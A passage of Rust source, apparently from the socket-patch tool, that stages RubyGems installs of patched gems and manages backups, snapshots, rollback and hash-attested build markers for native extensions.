                        abi_of_home(&copy.home).is_none_or(|home_abi| home_abi == abi)
                    } else {
                        installed
                            .iter()
                            .any(|dir| dir.file_name().map(|n| n.to_os_string()) == abi_dir)
                    };
                    (!owns).then(|| {
                        format!(
                            "{} builds extensions into {}, and this gem home's are built for \
                             another Ruby ABI",
                            ruby.display(),
                            extensions_dir.display()
                        )
                    })
                }
            },
        };
        if let Some(why) = disowned {
            reasons.push(why);
            continue;
        }
        return Ok(Probe {
            ruby,
            gem_dir: copy.gem_dir.clone(),
            extension_dir,
            lib_dir: copy.gem_dir.join(&require_path),
            require_path,
            require_paths,
            facts,
        });
    }
    Err(format!(
        "no Ruby owning this install was found ({})",
        reasons.join("; ")
    ))
}

/// A `.gem` RubyGems installed into a stage home ([`install_staged`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct StagedInstall {
    /// `<stage home>/gems/<full_name>`: the extracted gem, with the built
    /// artifacts' copies under its require dir.
    pub gem_dir: PathBuf,
    /// The extension dir the build left in the stage home.
    pub extension_dir: PathBuf,
    /// The installed copy's extension dir, which the staged one replaces:
    /// the same `extensions/<platform>/<abi>/<full_name>` under its home.
    pub installed_extension_dir: PathBuf,
}

/// The `sp_installed` line of a [`RubyRun::Install`] run: the installed
/// gem's full name and its extension dir.
fn parse_installed(stdout: &str) -> Option<(String, PathBuf)> {
    stdout.lines().find_map(|line| {
        let mut fields = line.split('\t');
        (fields.next()? == "sp_installed").then_some(())?;
        let (full_name, ext) = (fields.next()?, fields.next()?);
        (!full_name.is_empty() && !ext.is_empty())
            .then(|| (full_name.to_string(), PathBuf::from(ext)))
    })
}

/// Install the verified `.gem` at `archive` into the empty `stage_home`
/// with the Ruby that owns the installed copy at `installed`, so the gem
/// and the extension RubyGems compiles from it can replace that copy's
/// (the hosted stale-install refresh, [`crate::patch::gem_refresh`]).
/// Nothing of the installed copy is changed. The Ruby is found as for a
/// rebuild ([`find_ruby`]): the one whose extension dir for the gem is the
/// installed one, so the staged build has the installed build's platform
/// and ABI. `kind` says which gem `archive` is, for the build's progress
/// line: `patched`, or `upstream` when an unwind puts that one back
/// (#2152). `Err` says why there is no staged install to use.
pub(crate) async fn install_staged(
    installed: &Path,
    archive: &Path,
    kind: &str,
    stage_home: &Path,
    env: &RubyEnv,
) -> Result<StagedInstall, String> {
    let copy = GemCopy::of(installed)
        .ok_or_else(|| format!("{} is not a RubyGems install", installed.display()))?;
    if let Err(e) = recover_interrupted_rebuild(&copy).await {
        return Err(recovery_refusal(&copy, &e));
    }
    let preflight = rebuild_preflight(&copy, env, false).await?;
    let probe = find_ruby(&copy, env, preflight, None).await?;
    let label = ext_dir_label(&copy.home, &probe.extension_dir);
    if confined_ext_dir(&copy, &label).is_none() {
        return Err(format!(
            "its extension is built into {}, outside its gem home",
            probe.extension_dir.display()
        ));
    }
    let run = RubyRun::Install {
        archive,
        stage_home,
    };
    let stdout = run_build(&probe, run, &copy, env, &format!("its {kind} gem")).await?;
    let (full_name, built) = parse_installed(&stdout)
        .ok_or_else(|| format!("{}: unreadable install output", probe.ruby.display()))?;
    let staged = StagedInstall {
        gem_dir: stage_home.join("gems").join(&copy.full_name),
        extension_dir: stage_home.join(&label),
        installed_extension_dir: probe.extension_dir,
    };
    if full_name != copy.full_name || !same_path(&built, &staged.extension_dir) {
        return Err(format!(
            "RubyGems installed {full_name} with its extension in {}, not {} in {}",
            built.display(),
            copy.full_name,
            staged.extension_dir.display()
        ));
    }
    if !is_real_dir(&staged.gem_dir) || !staged.extension_dir.join(BUILD_COMPLETE).is_file() {
        return Err("the build exited cleanly but left no finished extension".to_string());
    }
    Ok(staged)
}

/// Every regular file under `dir`, relative and `/`-separated, sorted.
/// Links are neither followed nor listed.
fn tree_files(dir: &Path) -> Vec<String> {
    crate::utils::fs::walk_dir(dir)
        .follow_links(false)
        .sort_by_file_name()
        .into_iter()
        .flatten()
        .filter(|entry| entry.file_type().is_file())
        .filter_map(|entry| {
            let rel = entry.path().strip_prefix(dir).ok()?;
            Some(
                rel.components()
                    .map(|c| c.as_os_str().to_string_lossy().into_owned())
                    .collect::<Vec<_>>()
                    .join("/"),
            )
        })
        .collect()
}

/// The artifacts of the extension dir `dir`: its files ([`tree_files`]),
/// RubyGems' metadata files at the top level aside.
fn artifact_rels(dir: &Path) -> Vec<String> {
    tree_files(dir)
        .into_iter()
        .filter(|rel| !EXT_DIR_METADATA.contains(&rel.as_str()) && rel != MARKER_FILE)
        .collect()
}

/// An extension-dir artifact's copy in the gem's require dir, relative to
/// the gem dir (`a/a.so` → `lib/a/a.so`). `None` when the require dir is
/// not inside the gem dir.
fn lib_rel(probe: &Probe, rel: &str) -> Option<String> {
    let lib = probe.lib_dir.strip_prefix(&probe.gem_dir).ok()?;
    let s = lib
        .join(rel)
        .components()
        .map(|c| c.as_os_str().to_string_lossy().into_owned())
        .collect::<Vec<_>>()
        .join("/");
    is_safe_relative_subpath(&s).then_some(s)
}

/// A fresh copy of the tree `from` at `to` (replacing it).
fn copy_tree_sync(from: &Path, to: &Path) -> std::io::Result<()> {
    crate::patch::copy_tree::copy_tree_blocking(from, to, None)
}

/// Replace `dst` through a stage beside it and a rename, never rewriting
/// its inode: a running Ruby may have the old `.so` / `.bundle` mapped, and
/// rewriting those pages under it crashes it. `fill` writes the stage.
fn replace_file(
    dst: &Path,
    fill: impl FnOnce(&Path) -> std::io::Result<()>,
) -> std::io::Result<()> {
    let leaf = dst
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    let stage = dst.with_file_name(format!(".{leaf}.socket-patch-stage"));
    if let Some(parent) = dst.parent() {
        std::fs::create_dir_all(parent)?;
    }
    let _ = std::fs::remove_file(&stage);
    let filled = fill(&stage).and_then(|()| std::fs::rename(&stage, dst));
    if filled.is_err() {
        let _ = std::fs::remove_file(&stage);
    }
    filled
}

fn remove_dir_if_exists(dir: &Path) -> std::io::Result<()> {
    match std::fs::symlink_metadata(dir) {
        Ok(_) => crate::patch::copy_tree::force_remove_dir_all(dir),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(()),
        Err(e) => Err(e),
    }
}

/// The backup's description.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct BackupInfo {
    /// As [`BuildMarker::extension_dir`].
    extension_dir: String,
    /// The extension dir existed (its tree is under `ext/`).
    had_extension_dir: bool,
    /// The files of the gem dir backed up under `lib/` (paths relative to
    /// the gem dir): the lib copies of the extension dir's artifacts, and
    /// every file of the gem's own tree an in-place build replaced or
    /// removed ([`back_up_tree_changes`]).
    lib_files: Vec<String>,
    /// The files an in-place build added to the gem's own tree (paths
    /// relative to the gem dir): `rollback` removes them.
    #[serde(default)]
    created_files: Vec<String>,
    /// The backup is of a precompiled copy: `lib_files` are the prebuilt
    /// binaries a build of the source gem replaced, and there is no
    /// extension dir.
    #[serde(default)]
    grafted: bool,
    /// Build inputs of the record that the installed copy did not hold and
    /// the patch wrote into it (normalized paths): `rollback` removes them
    /// instead of restoring content the copy never held
    /// ([`rollback_files`]).
    #[serde(default)]
    absent_files: Vec<String>,
}

/// [`BuildMarker::extension_dir`] for `ext_dir` (one of the copy's
/// installed extension dirs, [`find_ruby`]): relative to `home`, compared
/// canonically too (Ruby and the crawler may spell the same dir
/// differently through a symlink: `/tmp` vs `/private/tmp`), so the
/// record survives the project moving.
fn ext_dir_label(home: &Path, ext_dir: &Path) -> String {
    let canonical_rel = || {
        let (home, ext) = (canonical(home)?, canonical(ext_dir)?);
        ext.strip_prefix(&home).ok().map(Path::to_path_buf)
    };
    let rel = ext_dir
        .strip_prefix(home)
        .ok()
        .map(Path::to_path_buf)
        .or_else(canonical_rel);
    match rel.as_deref().ok_or(()) {
        Ok(rel) => rel
            .components()
            .map(|c| c.as_os_str().to_string_lossy().into_owned())
            .collect::<Vec<_>>()
            .join("/"),
        Err(_) => ext_dir.display().to_string(),
    }
}

/// Back up the original build of `copy` (its extension dir and the lib
/// copies of its artifacts) to [`BACKUP_DIR`], unless a backup exists or the
/// current build is one socket-patch made (a marker exists: its original is
/// gone). Staged and renamed into place, so a backup dir is always whole.
/// The backup also lists `absent`, the record's files the copy did not hold
/// ([`files_as_installed`]); one that exists learns of those it does not
/// list. `Ok(true)` when this call made the backup.
fn back_up_original(copy: &GemCopy, probe: &Probe, absent: &[String]) -> std::io::Result<bool> {
    let backup = copy.gem_dir.join(BACKUP_DIR);
    // "Not there" is the one answer a new backup is made on: a backup or a
    // marker that cannot be probed may hold the original build already.
    if try_entry_type(&backup)?.is_some() {
        note_absent_files(&backup, absent)?;
        return Ok(false);
    }
    if try_entry_type(&copy.gem_dir.join(MARKER_FILE))?.is_some() {
        return Ok(false);
    }
    let stage = copy.gem_dir.join(format!("{BACKUP_DIR}.tmp"));
    remove_dir_if_exists(&stage)?;
    std::fs::create_dir_all(&stage)?;
    let had_extension_dir = probe.extension_dir.is_dir();
    let mut lib_files = Vec::new();
    if had_extension_dir {
        copy_tree_sync(&probe.extension_dir, &stage.join("ext"))?;
        for rel in artifact_rels(&probe.extension_dir) {
            let Some(lib) = lib_rel(probe, &rel) else {
                continue;
            };
            // Only a regular file: a FIFO there would block the read.
            let src = copy.gem_dir.join(&lib);
            if let Ok(bytes) = read_regular_to_bytes_sync(&src) {
                let dst = stage.join("lib").join(&lib);
                if let Some(parent) = dst.parent() {
                    std::fs::create_dir_all(parent)?;
                }
                std::fs::write(&dst, bytes)?;
                // The copy's mode too (RubyGems installs a shared object
                // executable), so the restore gives back the file as it was.
                if let Ok(meta) = std::fs::metadata(&src) {
                    let _ = std::fs::set_permissions(&dst, meta.permissions());
                }
                lib_files.push(lib);
            }
        }
    }
    let info = BackupInfo {
        extension_dir: ext_dir_label(&copy.home, &probe.extension_dir),
        had_extension_dir,
        lib_files,
        absent_files: absent.to_vec(),
        ..BackupInfo::default()
    };
    write_backup_info(&stage, &info)?;
    std::fs::rename(&stage, &backup)?;
    Ok(true)
}

/// The description of the backup dir `backup`, when it has a readable one.
fn read_backup_info(backup: &Path) -> Option<BackupInfo> {
    try_read_backup_info(backup).ok().flatten()
}

/// [`read_backup_info`] for a caller that is about to add to the backup,
/// and must not take a description it cannot read for none: `Ok(None)`
/// only when the backup has no description file. One that cannot be
/// probed, read or parsed is an error naming it. (A rollback removes what
/// the marker lists and the backup does not hold: a build recorded in the
/// marker and not in a backup that is there would lose its files to it.)
fn try_read_backup_info(backup: &Path) -> std::io::Result<Option<BackupInfo>> {
    let path = backup.join(BACKUP_INFO);
    if try_entry_type(&path)?.is_none() {
        return Ok(None);
    }
    let unreadable = |why: String| {
        std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            format!(
                "{} could not be read as a backup's description ({why})",
                path.display()
            ),
        )
    };
    let bytes = read_regular_to_bytes_sync(&path).map_err(|e| unreadable(e.to_string()))?;
    serde_json::from_slice(&bytes)
        .map(Some)
        .map_err(|e| unreadable(e.to_string()))
}

/// Write a backup's description into `dir`: staged beside its place and
/// renamed, so it is always whole.
fn write_backup_info(dir: &Path, info: &BackupInfo) -> std::io::Result<()> {
    let stage = dir.join(format!("{BACKUP_INFO}.tmp"));
    std::fs::write(
        &stage,
        serde_json::to_vec_pretty(info).map_err(std::io::Error::other)?,
    )?;
    std::fs::rename(&stage, dir.join(BACKUP_INFO))
}

/// Add `absent` (files a later apply writes into a copy that did not hold
/// them) to an existing backup's list, so `rollback` removes them too. A
/// backup that is not a dir this tool wrote is left as it is.
fn note_absent_files(backup: &Path, absent: &[String]) -> std::io::Result<()> {
    if absent.is_empty() || !is_real_dir(backup) {
        return Ok(());
    }
    let Some(mut info) = try_read_backup_info(backup)? else {
        return Ok(());
    };
    let before = info.absent_files.len();
    for path in absent {
        if !info.absent_files.contains(path) {
            info.absent_files.push(path.clone());
        }
    }
    if info.absent_files.len() != before {
        write_backup_info(backup, &info)?;
    }
    Ok(())
}

/// One lib copy read into memory: gem-dir-relative path, bytes, mode.
type LibSnapshot = (String, Vec<u8>, std::fs::Permissions);

/// The lib copies of an extension dir's artifacts, read into memory.
fn snapshot_lib_copies(copy: &GemCopy, probe: &Probe, rels: &[String]) -> Vec<LibSnapshot> {
    rels.iter()
        .filter_map(|rel| lib_rel(probe, rel))
        .filter_map(|lib| {
            let path = copy.gem_dir.join(&lib);
            let perms = std::fs::metadata(&path).ok()?.permissions();
            let bytes = read_regular_to_bytes_sync(&path).ok()?;
            Some((lib, bytes, perms))
        })
        .collect()
}

/// State a build moved aside, to put back if it fails.
struct Aside {
    /// The previous extension dir, parked beside itself
    /// ([`parked_build_path`]).
    old_ext: Option<PathBuf>,
    /// The previous build's lib copies.
    lib: Vec<LibSnapshot>,
    /// The rebuild lock on the parked dir ([`lock_build_dir`]), held until
    /// the build is committed or put back.
    _lock: Option<std::fs::File>,
}

/// Move the current build out of the way of a fresh one.
///
/// Everything a run that dies mid-build needs put right stays on disk:
/// the previous build is parked, not deleted, and its marker (if it had
/// one) is left where it is until a finished build's marker replaces it,
/// so [`recover_interrupted_rebuild`] can put the copy back together.
fn set_aside(copy: &GemCopy, probe: &Probe) -> std::io::Result<Aside> {
    let ext = &probe.extension_dir;
    let rels = if ext.is_dir() {
        artifact_rels(ext)
    } else {
        Vec::new()
    };
    let lib = snapshot_lib_copies(copy, probe, &rels);
    let (old_ext, lock) = if ext.is_dir() {
        // Locked before it is parked: from the moment the parked dir is
        // there, another run sees a rebuild that is still alive.
        let lock = lock_build_dir(ext)?;
        let parked = parked_build_path(ext);
        remove_dir_if_exists(&parked)?;
        std::fs::rename(ext, &parked)?;
        (Some(parked), lock)
    } else {
        (None, None)
    };
    Ok(Aside {
        old_ext,
        lib,
        _lock: lock,
    })
}

/// Undo a failed build: drop what it produced (its extension dir and any lib
/// copy it created), and put the previous build back. Its marker never left.
fn put_back(copy: &GemCopy, probe: &Probe, aside: Aside) -> std::io::Result<()> {
    let ext = &probe.extension_dir;
    let produced = if ext.is_dir() {
        artifact_rels(ext)
    } else {
        Vec::new()
    };
    let kept: Vec<&str> = aside.lib.iter().map(|(p, _, _)| p.as_str()).collect();
    for rel in &produced {
        if let Some(lib) = lib_rel(probe, rel) {
            if !kept.contains(&lib.as_str()) {
                let _ = std::fs::remove_file(copy.gem_dir.join(&lib));
            }
        }
    }
    remove_dir_if_exists(ext)?;
    if let Some(old) = &aside.old_ext {
        std::fs::rename(old, ext)?;
    }
    for (lib, bytes, perms) in &aside.lib {
        replace_file(&copy.gem_dir.join(lib), |stage| {
            std::fs::write(stage, bytes)?;
            std::fs::set_permissions(stage, perms.clone())
        })?;
    }
    Ok(())
}

/// After a successful build: record the marker, drop the old build.
fn commit_build(
    copy: &GemCopy,
    probe: &Probe,
    scope: &NativeScope,
    files: &HashMap<String, PatchFileInfo>,
    aside: &Aside,
    in_tree: &[String],
) -> std::io::Result<()> {
    let ext = &probe.extension_dir;
    let mut marker = BuildMarker {
        schema: MARKER_SCHEMA,
        extension_dir: ext_dir_label(&copy.home, ext),
        ..BuildMarker::default()
    };
    for key in &scope.inputs {
        if let Some(info) = files.get(key) {
            marker.sources.insert(
                normalize_file_path(key).to_string(),
                info.after_hash.clone(),
            );
        }
    }
    for rel in artifact_rels(ext) {
        let hash = compute_file_git_sha256_sync(&ext.join(&rel))?;
        if let Some(lib) = lib_rel(probe, &rel) {
            if let Ok(lib_hash) = compute_file_git_sha256_sync(&copy.gem_dir.join(&lib)) {
                marker.lib_artifacts.insert(lib, lib_hash);
            }
        }
        marker.ext_artifacts.insert(rel, hash);
    }
    // What the build left in the gem's own tree for Ruby to load is
    // attested like the copies RubyGems makes there.
    for rel in in_tree {
        let hash = compute_file_git_sha256_sync(&copy.gem_dir.join(rel))?;
        marker.lib_artifacts.insert(rel.clone(), hash);
    }
    write_marker(copy, &marker)?;
    if let Some(old) = &aside.old_ext {
        let _ = remove_dir_if_exists(old);
    }
    Ok(())
}

/// Record `marker` in the gem dir: staged beside its place and renamed, so
/// a marker is always whole.
fn write_marker(copy: &GemCopy, marker: &BuildMarker) -> std::io::Result<()> {
    let bytes = serde_json::to_vec_pretty(marker).map_err(std::io::Error::other)?;
    let marker_path = copy.gem_dir.join(MARKER_FILE);
    let stage = copy.gem_dir.join(format!("{MARKER_FILE}.tmp"));
    let written =
        std::fs::write(&stage, bytes).and_then(|()| std::fs::rename(&stage, &marker_path));
    if written.is_err() {
        let _ = std::fs::remove_file(&stage);
    }
    written
}

/// Whether a gem-dir path is one of this module's own entries there
/// ([`OWN_ENTRY_PREFIX`]): never part of the gem's tree.
fn is_own_entry(rel: &str) -> bool {
    rel.split('/')
        .next()
        .is_some_and(|top| top.starts_with(OWN_ENTRY_PREFIX))
}

/// The files of the gem's own tree ([`tree_files`]), this module's entries
/// aside.
fn gem_tree_files(gem_dir: &Path) -> Vec<String> {
    tree_files(gem_dir)
        .into_iter()
        .filter(|rel| !is_own_entry(rel))
        .collect()
}

/// [`tree_files`] for a caller that acts on what the listing lacks (a file
/// that is not in a snapshot is removed; one that was not snapshotted
/// cannot be put back): `Err`, naming the tree, when any part of it cannot
/// be read, where `tree_files` leaves that part out. Only a `dir` that is
/// not there has no files.
fn try_tree_files(dir: &Path) -> std::io::Result<Vec<String>> {
    if try_entry_type(dir)?.is_none() {
        return Ok(Vec::new());
    }
    let mut files = Vec::new();
    for entry in crate::utils::fs::walk_dir(dir)
        .follow_links(false)
        .sort_by_file_name()
    {
        let entry = entry.map_err(|e| {
            let kind = e
                .io_error()
                .map_or(std::io::ErrorKind::Other, std::io::Error::kind);
            std::io::Error::new(kind, format!("{} could not be listed ({e})", dir.display()))
        })?;
        if !entry.file_type().is_file() {
            continue;
        }
        if let Ok(rel) = entry.path().strip_prefix(dir) {
            files.push(
                rel.components()
                    .map(|c| c.as_os_str().to_string_lossy().into_owned())
                    .collect::<Vec<_>>()
                    .join("/"),
            );
        }
    }
    Ok(files)
}

/// [`gem_tree_files`], failing where it would leave part of the tree out
/// ([`try_tree_files`]).
fn try_gem_tree_files(gem_dir: &Path) -> std::io::Result<Vec<String>> {
    Ok(try_tree_files(gem_dir)?
        .into_iter()
        .filter(|rel| !is_own_entry(rel))
        .collect())
}

/// The gem's own tree as it was before an in-place build: a copy of every
/// file, beside the parked build ([`tree_snapshot_path`]).
///
/// A build run in the installed tree writes there too: its objects and
/// Makefiles, and for a gem that loads its library from its own tree (an
/// FFI gem built with `ffi-compiler`, a Rakefile build), the compiled code
/// itself. Nothing says ahead of the build which files those are, so the
/// whole tree is kept until the build is committed or undone: a failed
/// build is undone from it ([`restore_tree`]), and a finished one backs up
/// what it replaced from it ([`back_up_tree_changes`]).
///
/// The record's own files are no part of it: the patch writes them and
/// `rollback` puts them back, before or after a build is undone, and a
/// snapshot that held them would undo that with it. Their paths are kept
/// beside the copies ([`SNAPSHOT_LEFT`]), so a later run knows them too.
///
/// It is taken while the parked build is locked and dropped before that
/// lock is, so one that is found without a parked build belongs to no run
/// ([`recover_interrupted_rebuild`]).
struct TreeSnapshot {
    dir: PathBuf,
    /// Gem-dir path → git-sha256, for every file copied.
    files: BTreeMap<String, String>,
    /// The record's files (gem-dir paths), left as they are.
    left: Vec<String>,
}

/// The copies of a [`TreeSnapshot`], inside its dir.
const SNAPSHOT_TREE: &str = "tree";
/// The paths a [`TreeSnapshot`] leaves alone, inside its dir: a JSON list.
const SNAPSHOT_LEFT: &str = "left.json";

/// What a build did to the gem's own tree, against its [`TreeSnapshot`].
#[derive(Debug, Default, PartialEq, Eq)]
struct TreeChanges {
    /// Files the tree held that the build replaced or removed.
    replaced: Vec<String>,
    /// Files the build added.
    created: Vec<String>,
}

/// Copy `from` to `to` with its mode, creating `to`'s directory.
/// The git-sha256 of what was copied.
fn copy_file_with_mode(from: &Path, to: &Path) -> std::io::Result<String> {
    if let Some(parent) = to.parent() {
        std::fs::create_dir_all(parent)?;
    }
    let bytes = read_regular_to_bytes_sync(from)?;
    std::fs::write(to, &bytes)?;
    std::fs::set_permissions(to, std::fs::metadata(from)?.permissions())?;
    Ok(compute_git_sha256_from_bytes(&bytes))
}

/// Take the [`TreeSnapshot`] of `copy` beside its extension dir `ext`,
/// leaving the paths `left` out: staged and renamed into place, so a
/// snapshot dir is always whole.
fn snapshot_tree(copy: &GemCopy, ext: &Path, left: &[String]) -> std::io::Result<TreeSnapshot> {
    let dir = tree_snapshot_path(ext);
    let stage = tree_snapshot_stage(&dir);
    remove_dir_if_exists(&dir)?;
    remove_dir_if_exists(&stage)?;
    std::fs::create_dir_all(&stage)?;
    let taken = (|| {
        let mut files = BTreeMap::new();
        // The whole tree, or no snapshot: a file that is not in it is one
        // the undo of a failed build removes.
        for rel in try_gem_tree_files(&copy.gem_dir)? {
            if left.contains(&rel) {
                continue;
            }
            let src = copy.gem_dir.join(&rel);
            let hash = copy_file_with_mode(&src, &stage.join(SNAPSHOT_TREE).join(&rel))?;
            files.insert(rel, hash);
        }
        std::fs::write(
            stage.join(SNAPSHOT_LEFT),
            serde_json::to_vec(left).map_err(std::io::Error::other)?,
        )?;
        std::fs::rename(&stage, &dir)?;
        Ok(files)
    })();
    match taken {
        Ok(files) => Ok(TreeSnapshot {
            dir,
            files,
            left: left.to_vec(),
        }),
        Err(e) => {
            let _ = remove_dir_if_exists(&stage);
            Err(e)
        }
    }
}

/// The [`TreeChanges`] of `copy` since `snapshot` was taken.
fn tree_changes(copy: &GemCopy, snapshot: &TreeSnapshot) -> TreeChanges {
    let now: BTreeMap<String, Option<String>> = gem_tree_files(&copy.gem_dir)
        .into_iter()
        .filter(|rel| !snapshot.left.contains(rel))
        .map(|rel| {
            let hash = compute_file_git_sha256_sync(&copy.gem_dir.join(&rel)).ok();
            (rel, hash)
        })
        .collect();
    TreeChanges {
        replaced: snapshot
            .files
            .iter()
            .filter(|(rel, hash)| now.get(*rel).and_then(Option::as_ref) != Some(*hash))
            .map(|(rel, _)| rel.clone())
            .collect(),
        created: now
            .into_keys()
            .filter(|rel| !snapshot.files.contains_key(rel))
            .collect(),
    }
}

/// Put the gem's own tree back as the snapshot at `snapshot_dir` holds it:
/// files that are not in it go, files that differ from it or are gone come
/// back (through [`replace_file`]), and the snapshot is dropped. A file
/// that is as it was is not written, and the paths the snapshot left out
/// are not touched. A snapshot that does not say which those are is not
/// used: `Err`, with the tree as it is. Neither is one whose copies cannot
/// all be listed, nor is a tree that cannot be: every file the listing of
/// the snapshot lacks is removed, so a listing that left some out would
/// delete the gem's own files ([`try_tree_files`]). Nor is one that names a
/// file under a link in the gem dir, which would be written through it.
fn restore_tree(copy: &GemCopy, snapshot_dir: &Path) -> std::io::Result<()> {
    let left: Vec<String> = serde_json::from_slice(&read_regular_to_bytes_sync(
        &snapshot_dir.join(SNAPSHOT_LEFT),
    )?)
    .map_err(std::io::Error::other)?;
    let saved_tree = snapshot_dir.join(SNAPSHOT_TREE);
    let kept: std::collections::BTreeSet<String> =
        try_tree_files(&saved_tree)?.into_iter().collect();
    // Each file goes back by path. A snapshot this module took holds no
    // file under a link (links are not walked when it is taken), so one
    // that names such a path was not taken of this tree: a gem home can
    // come from the repository being scanned, with a snapshot planted
    // beside a parked build and a link in the gem dir to write through.
    // Checked for every file before any is removed or written.
    for rel in &kept {
        let path = copy.gem_dir.join(rel);
        if let Some(link) = crate::utils::containment::try_linked_level(&copy.gem_dir, &path)? {
            return Err(std::io::Error::new(
                std::io::ErrorKind::InvalidData,
                format!(
                    "{} is a symlink, and the snapshot at {} names {rel} under it",
                    link.display(),
                    snapshot_dir.display()
                ),
            ));
        }
    }
    for rel in try_gem_tree_files(&copy.gem_dir)? {
        if !kept.contains(&rel) && !left.contains(&rel) {
            std::fs::remove_file(copy.gem_dir.join(&rel))?;
        }
    }
    for rel in &kept {
        let (saved, path) = (saved_tree.join(rel), copy.gem_dir.join(rel));
        let same = is_real_file(&path)
            && compute_file_git_sha256_sync(&path).ok()
                == compute_file_git_sha256_sync(&saved).ok();
        if !same {
            replace_with_file(&saved, &path, None)?;
        }
    }
    remove_dir_if_exists(snapshot_dir)
}

/// Whether the in-place build that took the snapshot at `snapshot` was
/// committed: the extension dir `ext` is a finished build, and the copy's
/// marker was written after the snapshot was taken and still names, hash
/// for hash, what is in the gem's tree. ([`commit_build`] writes the
/// marker before it drops the parked build, and the snapshot goes after
/// both.)
///
/// With no marker file there, no build was recorded. A marker that cannot
/// be probed says neither: `Err`, and the tree is not touched on a guess.
fn build_committed_since(copy: &GemCopy, ext: &Path, snapshot: &Path) -> std::io::Result<bool> {
    let marker = copy.gem_dir.join(MARKER_FILE);
    if try_entry_type(&marker)?.is_none() {
        return Ok(false);
    }
    let written = |path: &Path| std::fs::symlink_metadata(path).and_then(|meta| meta.modified());
    let (Ok(marked), Ok(taken)) = (written(&marker), written(snapshot)) else {
        return Ok(false);
    };
    Ok(ext.join(BUILD_COMPLETE).is_file()
        && marked >= taken
        && read_marker_sync(&copy.gem_dir).is_some_and(|marker| {
            !marker.grafted
                && marker.lib_artifacts.iter().all(|(rel, hash)| {
                    is_safe_relative_subpath(rel)
                        && compute_file_git_sha256_sync(&copy.gem_dir.join(rel))
                            .is_ok_and(|now| &now == hash)
                })
        }))
}

/// Drop what a run that died left of a [`TreeSnapshot`] of `copy`, once no
/// parked build says a rebuild was under way: the tree it was taken of is
/// either untouched or the committed build's.
fn drop_stale_tree_snapshots(copy: &GemCopy) {
    for ext in extension_dir_slots(copy) {
        let snapshot = tree_snapshot_path(&ext);
        for dir in [tree_snapshot_stage(&snapshot), snapshot] {
            if is_real_dir(&dir) {
                let _ = remove_dir_if_exists(&dir);
            }
        }
    }
}

/// Add what an in-place build did to the gem's own tree (`changes`) to the
/// backup of the original build, so `rollback` undoes it
/// ([`restore_backup`]): the content each replaced file had before the
/// build, from `snapshot`, and the names of the files it added. The
/// products taken out of the build's way (`removed`) count as replaced
/// whether or not they came back with other bytes: the marker lists them,
/// and the restore removes whatever a marker lists that the backup does
/// not hold. A file the
/// backup already holds, or already lists as added by an earlier build, is
/// left as recorded: that is the original, and this build ran over
/// socket-patch's own. Without a backup of a build RubyGems made there is
/// nothing to add to (the original is gone, and `rollback` rebuilds).
///
/// "Without a backup" is a backup dir, or its description, that is not
/// there. One that is there and cannot be probed or read is an error: the
/// build is then not recorded, and is undone
/// ([`try_read_backup_info`]).
fn back_up_tree_changes(
    copy: &GemCopy,
    snapshot: &TreeSnapshot,
    removed: &[String],
    changes: &TreeChanges,
) -> std::io::Result<()> {
    let backup = copy.gem_dir.join(BACKUP_DIR);
    if !try_entry_type(&backup)?.is_some_and(|kind| kind.is_dir()) {
        return Ok(());
    }
    let Some(mut info) = try_read_backup_info(&backup)?.filter(|info| !info.grafted) else {
        return Ok(());
    };
    let before = (info.lib_files.len(), info.created_files.len());
    let recorded = |info: &BackupInfo, rel: &String| {
        info.lib_files.contains(rel) || info.created_files.contains(rel)
    };
    for rel in changes.replaced.iter().chain(removed) {
        if !recorded(&info, rel) {
            let saved = snapshot.dir.join(SNAPSHOT_TREE).join(rel);
            copy_file_with_mode(&saved, &backup.join("lib").join(rel))?;
            info.lib_files.push(rel.clone());
        }
    }
    for rel in &changes.created {
        if !recorded(&info, rel) {
            info.created_files.push(rel.clone());
        }
    }
    if before != (info.lib_files.len(), info.created_files.len()) {
        write_backup_info(&backup, &info)?;
    }
    Ok(())
}

/// The files an in-place build left in the gem's own tree for Ruby to load
/// ([`is_loadable`]), to attest in its marker: those of `changes`, the
/// products it was made to build again (`removed`), and those the backup
/// says an earlier build of socket-patch's replaced or added. A build that
/// writes the same bytes again changes none of the last two.
fn in_tree_artifacts(
    copy: &GemCopy,
    probe: &Probe,
    removed: &[String],
    changes: &TreeChanges,
) -> Vec<String> {
    let dlext = probe.facts.as_ref().map(|facts| facts.dlext.as_str());
    let recorded = read_backup_info(&copy.gem_dir.join(BACKUP_DIR))
        .filter(|info| !info.grafted)
        .map(|info| [info.lib_files, info.created_files].concat())
        .unwrap_or_default();
    let mut rels: Vec<String> = changes
        .replaced
        .iter()
        .chain(&changes.created)
        .chain(removed)
        .chain(&recorded)
        .filter(|rel| is_safe_relative_subpath(rel) && !is_own_entry(rel))
        .filter(|rel| is_loadable(rel, &probe.require_paths, dlext))
        .filter(|rel| is_real_file(&copy.gem_dir.join(rel)))
        .cloned()
        .collect();
    rels.sort();
    rels.dedup();
    rels
}

/// The access time a build input is given before its build: earlier than
/// any file's modification time, so that a filesystem that records reads
/// lazily (Linux `relatime`, APFS) records the first read after it.
fn unread_time() -> std::time::SystemTime {
    std::time::UNIX_EPOCH + Duration::from_secs(1_000_000_000)
}

fn accessed(path: &Path) -> Option<std::time::SystemTime> {
    std::fs::symlink_metadata(path).ok()?.accessed().ok()
}

/// Give `path` the access time [`unread_time`]. `false` when the file
/// cannot take it, or the filesystem does not keep it as given.
fn mark_unread(path: &Path) -> bool {
    let times = std::fs::FileTimes::new().set_accessed(unread_time());
    // A file's owner sets its times through any handle on Unix, and a
    // patched file can be read-only (it keeps the gem's mode); Windows
    // wants a handle opened for writing. Opening a file is not a read.
    let set = [false, true].into_iter().any(|write| {
        std::fs::OpenOptions::new()
            .read(!write)
            .write(write)
            .open(path)
            .is_ok_and(|file| file.set_times(times).is_ok())
    });
    set && accessed(path) == Some(unread_time())
}

/// Whether a read of a file in `dir` shows in its access time. A
/// filesystem mounted `noatime`, and Windows by default, record none.
fn records_reads(dir: &Path) -> bool {
    let probe = dir.join(".socket-patch-read-probe");
    let recorded = std::fs::write(&probe, b"probe").is_ok()
        && mark_unread(&probe)
        && std::fs::read(&probe).is_ok()
        && accessed(&probe).is_some_and(|at| at != unread_time());
    let _ = std::fs::remove_file(&probe);
    recorded
}

/// A kernel watch on files for being opened or read (Linux inotify). It
